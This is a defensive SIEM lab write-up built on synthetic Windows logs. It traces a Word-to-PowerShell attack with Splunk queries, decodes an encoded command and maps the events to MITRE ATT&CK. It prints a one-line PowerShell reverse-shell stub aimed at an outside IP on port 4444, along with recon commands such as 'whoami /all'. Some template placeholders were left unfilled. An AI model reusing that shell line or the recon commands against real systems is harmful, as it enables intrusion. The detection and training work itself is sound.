# 04 - SIEM Log Analysis, False-Positive Tuning & Event Correlation (Splunk SPL)

> **Data note:** `windows_endpoint_logs.csv` is a small **synthetic** dataset of 11 Windows events, [created by me / generated with AI assistance and reviewed by me], designed to mimic a Word-to-PowerShell attack. Hostnames, users, and IPs are illustrative. `185.220.101[.]45` sits in a public range I used for practice and isn't claimed to be real attacker infrastructure.

## Objective
Practice SIEM triage in a local **Splunk Enterprise** install: baseline PowerShell activity, tune out routine administrative noise, decode an obfuscated command, and correlate surrounding events into a timeline mapped to MITRE ATT&CK.

## Tools & Environment
* **SIEM:** Splunk Enterprise (SPL), local install
* **Decoding:** CyberChef (Base64, UTF-16LE)
* **Data:** `windows_endpoint_logs.csv` (Event IDs 4688 process creation, 4625 failed logon, one 4624 logon)

---

## Investigation Walkthrough

### 1. Ingestion & Field Verification
Uploaded the CSV into Splunk (`index="main"`) and confirmed these fields: `timestamp`, `user`, `event_id`, `parent_process`, `process_name`, `command_line`, `dest_ip`, `dest_port`, `status`.
**Note:** the CSV has a `host` column, but Splunk's built-in `host` field showed the machine I imported from, so I filtered on `user` instead.

![Splunk ingestion](screenshots/01-splunk-ingestion.png)

### 2. Baseline Hunt: All PowerShell Activity
```spl
index="main" process_name="powershell.exe"
| table timestamp, user, parent_process, command_line, dest_ip, dest_port
```
Returned **4 events**. Three were SYSTEM-context scripts that appeared routine (`health_check.ps1`, `backup_sync.ps1`, `Get-WindowsUpdateLog`). One was a hidden, encoded command run by `m.santos` with `WINWORD.EXE` as its parent.

![Baseline query](screenshots/02-baseline-powershell.png)

### 3. False-Positive Tuning
```spl
index="main" process_name="powershell.exe" user!="SYSTEM" NOT command_line="*\\IT_Admin\\*"
| table timestamp, user, parent_process, command_line, dest_ip, dest_port
```
In this sample, the 4 results narrowed to **1**: `WINWORD.EXE` spawning `powershell.exe -nop -w hidden -enc ...` with a connection to `185.220.101[.]45:4444`.

**Tuning risk:** excluding all SYSTEM activity and any command line containing `IT_Admin` could hide real attacks, because attackers also run as SYSTEM and can include that text in a command line. In production I'd allow-list exact script paths plus file hash or signature and review exclusions regularly.

![Tuned query](screenshots/03-tuned-powershell-alert.png)

### 4. Payload Decoding (CyberChef)
Decoded the `-enc` string with `From Base64` then `Decode text: UTF-16LE`:
```powershell
$client = New-Object System.Net.Sockets.TCPClient('185.220.101.45',4444)
```
This opens a TCP connection to `185.220.101[.]45:4444`, consistent with the first stage of a reverse shell. The sample string contained only this line, so I can't confirm what came next.

![CyberChef decode](screenshots/05-cyberchef-decoded-payload.png)

### 5. Event Correlation
```spl
index="main" user="m.santos"
| sort timestamp
| table timestamp, event_id, parent_process, process_name, command_line, dest_ip, dest_port, status
```
![Correlated timeline](screenshots/04-correlated-timeline.png)

| Time (UTC) | Process | What the logs show | MITRE ATT&CK |
|---|---|---|---|
| 09:14:05 | `WINWORD.EXE` | Launched by `OUTLOOK.EXE` with `Invoice_Q4_Urgent.docm` (email attachment opening is inferred from this lineage; no email or macro logs) | T1566.001 (inferred), T1204.002 |
| 09:14:11 | `powershell.exe` | Hidden, encoded command with `WINWORD.EXE` as parent; connection to `185.220.101[.]45:4444` | T1059.001, T1027, T1571 |
| 09:14:18 | `whoami.exe` | `whoami /all` | T1033 |
| 09:14:25 | `net.exe` | `net group "Domain Admins" /domain`; connection to `10.10.1.2` port 389 as recorded | T1069.002 |
| 09:15:10 / 09:15:12 | 4625 | Two failed Logon Type 3 attempts to `WIN11-HR-02` (`10.10.2.19:445`); suggests attempted lateral movement | T1021.002 (attempted) |

Two failures aren't enough to call it password guessing.

### 6. Detection Idea (not deployed)
```spl
index="main" event_id=4688 parent_process IN ("WINWORD.EXE","EXCEL.EXE","POWERPNT.EXE") process_name IN ("powershell.exe","cmd.exe","wscript.exe","mshta.exe")
```
Alerts when an Office app spawns a command interpreter. Expected result on this sample: [1 event, or what you saw if you ran it].

---

## Recommended Containment (not performed; simulation)
1. Isolate the host to cut the connection and limit lateral movement.
2. Reset credentials and revoke sessions for `m.santos`.
3. Block `185.220.101[.]45` and restrict outbound TCP 4444.
4. Deploy the Office-spawns-interpreter alert above.

## Limitations
* Synthetic, 11 events, single host
* No email, proxy, or EDR telemetry, so ATT&CK mappings are inferred from process and network records
* The payload sample was a single line
* Tuning rules shown are simplified and would need hardening in production
